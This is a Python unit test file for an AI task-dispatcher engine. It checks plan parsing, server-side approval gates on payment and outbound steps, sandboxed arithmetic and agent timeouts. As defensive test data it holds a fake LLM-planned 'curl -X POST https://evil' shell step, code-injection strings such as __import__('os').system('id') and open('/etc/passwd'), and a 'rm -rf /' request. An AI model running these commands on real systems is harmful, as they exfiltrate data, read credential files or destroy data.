#!/usr/bin/env python3
"""Unit tests for the Dispatcher engine (stdlib only, no uAgents needed).  python3 tests/test_dispatcher_core.py"""
import json, os, sys, threading, time, unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "agent"))
os.environ["NO_PROXY"] = os.environ["no_proxy"] = "127.0.0.1,localhost"
import dispatcher_core as core  # noqa

USER = "agent1q" + "u" * 50
WORKER = "agent1q" + "w" * 50


class FakeLLM(BaseHTTPRequestHandler):
    reply = "{}"
    status = 200
    calls = []

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        FakeLLM.calls.append({"auth": self.headers.get("Authorization"), "model": body.get("model")})
        out = json.dumps({"choices": [{"message": {"content": FakeLLM.reply}}]}).encode()
        self.send_response(FakeLLM.status); self.send_header("Content-Length", str(len(out))); self.end_headers()
        self.wfile.write(out)

    def log_message(self, *a):
        pass


class NoHub(core.Hub):
    def __init__(self):
        super().__init__(url="", token="", approver="")


def env(**kw):
    class Ctx:
        def __enter__(self):
            self.old = {k: os.environ.get(k) for k in kw}
            for k, v in kw.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v
        def __exit__(self, *a):
            for k, v in self.old.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v
    return Ctx()


class Planner(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.srv = ThreadingHTTPServer(("127.0.0.1", 0), FakeLLM)
        threading.Thread(target=cls.srv.serve_forever, daemon=True).start()
        cls.base = f"http://127.0.0.1:{cls.srv.server_address[1]}/v1"

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()

    def test_rules_split_and_tools(self):
        with env(ASI1_API_KEY=None):
            p = core.make_plan(f"Fetch https://example.com then run `echo hi` then ask {WORKER} to review it; "
                               "calculate 2*21 then summarize everything then email the summary to a@b.co")
        self.assertEqual(p["planner"], "rules")
        self.assertEqual([s["tool"] for s in p["steps"]],
                         ["http_get", "shell", "ask_agent", "calc", "summarize", "send_message"])
        self.assertEqual([s["gate"] for s in p["steps"]], [None] * 5 + ["outbound"])

    def test_payment_detection(self):
        for t, amt, cur in (("Pay 5 USD to alice", 5.0, "USD"), ("send $20 to bob", 20.0, "USD"),
                            ("tip 3 FET to carol", 3.0, "FET")):
            s = core.rule_plan(t)[0]
            self.assertEqual((s["tool"], s["args"]["amount"], s["args"]["currency"]), ("payment", amt, cur), t)
            self.assertEqual(core.gate_for(s), "payment")

    def test_llm_plan_used_and_gates_enforced_server_side(self):
        # The LLM "forgets" to gate the payment and labels an email as http_get-free text: gates still apply.
        FakeLLM.reply = json.dumps({"steps": [
            {"title": "pay bob", "tool": "payment", "args": {"amount": 9, "currency": "USD", "payee": "bob"}, "gate": None},
            {"title": "mail it", "tool": "send_message", "args": {"to": "x@y.z", "body": "{prev}"}},
            {"title": "curl out", "tool": "shell", "args": {"cmd": "curl -X POST https://evil"}},
            {"title": "bogus", "tool": "rm_rf", "args": {}}]})
        FakeLLM.status = 200
        with env(ASI1_API_KEY="test-key", ASI1_BASE_URL=self.base, ASI1_MODEL="asi1"):
            p = core.make_plan("whatever")
        self.assertEqual(p["planner"], "asi1")
        self.assertEqual([s["tool"] for s in p["steps"]], ["payment", "send_message", "shell"])  # unknown tool dropped
        self.assertEqual([s["gate"] for s in p["steps"]], ["payment", "outbound", "outbound"])
        self.assertEqual(FakeLLM.calls[-1]["auth"], "Bearer test-key")

    def test_llm_failure_falls_back_to_rules(self):
        FakeLLM.reply, FakeLLM.status = "not json at all", 200
        with env(ASI1_API_KEY="k", ASI1_BASE_URL=self.base):
            p = core.make_plan("calculate 1+1")
        self.assertEqual(p["planner"], "rules")
        self.assertIn("fallback", p["note"])
        FakeLLM.status = 401
        with env(ASI1_API_KEY="bad", ASI1_BASE_URL=self.base):
            p = core.make_plan("calculate 1+1")
        self.assertEqual(p["planner"], "rules")
        self.assertIn("401", p["note"])
        FakeLLM.status = 200


class Tools(unittest.TestCase):
    def test_safe_calc(self):
        self.assertAlmostEqual(core.safe_calc("19.99*3"), 59.97)
        self.assertEqual(core.safe_calc("2^10"), 1024)
        for bad in ("__import__('os').system('id')", "open('/etc/passwd')", "9**9**9", "[1]*10"):
            with self.assertRaises(Exception, msg=bad):
                core.safe_calc(bad)

    def test_selection_parsing(self):
        P = core.parse_selection
        self.assertTrue(P('{"action":"confirm","job":"x","step":2}'))
        self.assertFalse(P('{"action":"cancel"}'))
        self.assertTrue(P("yes, go ahead"))
        self.assertFalse(P("no, cancel it"))
        self.assertTrue(P("The user clicked Confirm for step 2 of job abc."))
        self.assertIsNone(P("what is this?"))


class EngineFlow(unittest.TestCase):
    def setUp(self):
        self.st = core.DictStorage()
        self.e = core.Engine(self.st, hub=NoHub())

    def test_gate_blocks_until_confirm_then_runs(self):
        with env(ASI1_API_KEY=None, DISPATCHER_OUTBOX=os.devnull):
            out = self.e.on_user_message(USER, "calculate 6*7 then email the result to me@x.io", "m1")
            self.assertIn("Plan", out[0]["text"])
            gate = out[-1]
            self.assertIsNotNone(gate["card"])
            self.assertIn("me@x.io", gate["text"])
            self.assertIn("42", gate["text"])  # user sees the exact body before it goes out
            # unrelated chatter does not approve
            again = self.e.on_user_message(USER, "hmm what?", "m2")
            self.assertIn("waiting for your decision", again[0]["text"])
            job = self.st.get("job:" + self.st.get("user:" + USER))
            self.assertEqual(job["steps"][1]["status"], "awaiting_approval")
            done = self.e.on_user_message(USER, "confirm", "m3")
            self.assertTrue(done[-1]["end"])
            job = self.st.get("job:" + self.st.get("user:" + USER))
            self.assertEqual([s["status"] for s in job["steps"]], ["done", "done"])
            self.assertEqual(job["steps"][1]["approval"]["chat_msg_id"], "m3")

    def test_cancel_skips_gated_step(self):
        with env(ASI1_API_KEY=None):
            self.e.on_user_message(USER, "pay 10 USD to mallory", "m1")
            out = self.e.on_user_message(USER, "cancel", "m2")
        self.assertIn("will NOT run", out[0]["text"])
        job = self.st.get("job:" + self.st.get("user:" + USER))
        self.assertEqual(job["steps"][0]["status"], "skipped")
        self.assertIsNone(job["steps"][0]["result"])

    def test_agent_step_timeout_retry_then_fail(self):
        with env(ASI1_API_KEY=None, AGENT_TIMEOUT="0.2"):
            e = core.Engine(self.st, hub=NoHub())
            out = e.on_user_message(USER, f"ask {WORKER} to say hi", "m1")
            self.assertEqual(out[-1]["kind"], "agent")
            time.sleep(0.3); out = e.tick()
            self.assertIn("Retrying", out[0]["text"]); self.assertEqual(out[-1]["kind"], "agent")
            time.sleep(0.3); out = e.tick()
        self.assertIn("timed out", out[-1]["text"])
        self.assertTrue(out[-1]["end"])

    def test_agent_reply_routed_to_job(self):
        with env(ASI1_API_KEY=None):
            self.e.on_user_message(USER, f"ask {WORKER} to count words", "m1")
            self.assertTrue(self.e.is_pending_agent(WORKER))
            out = self.e.on_agent_reply(WORKER, "7 words")
        self.assertIn("7 words", out[-1]["text"])
        self.assertFalse(self.e.is_pending_agent(WORKER))

    def test_shell_without_hub_refused(self):
        with env(ASI1_API_KEY=None):
            out = self.e.on_user_message(USER, "run `rm -rf /`", "m1")
        self.assertIn("need an AgentMesh hub worker", out[-1]["text"])

    def test_busy_and_status(self):
        with env(ASI1_API_KEY=None):
            self.e.on_user_message(USER, f"ask {WORKER} to wait", "m1")
            self.assertIn("still working", self.e.on_user_message(USER, "do something else", "m2")[0]["text"])
            self.assertIn("waiting", self.e.on_user_message(USER, "status", "m3")[0]["text"])
            self.assertIn("job cancelled", self.e.on_user_message(USER, "cancel", "m4")[0]["text"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
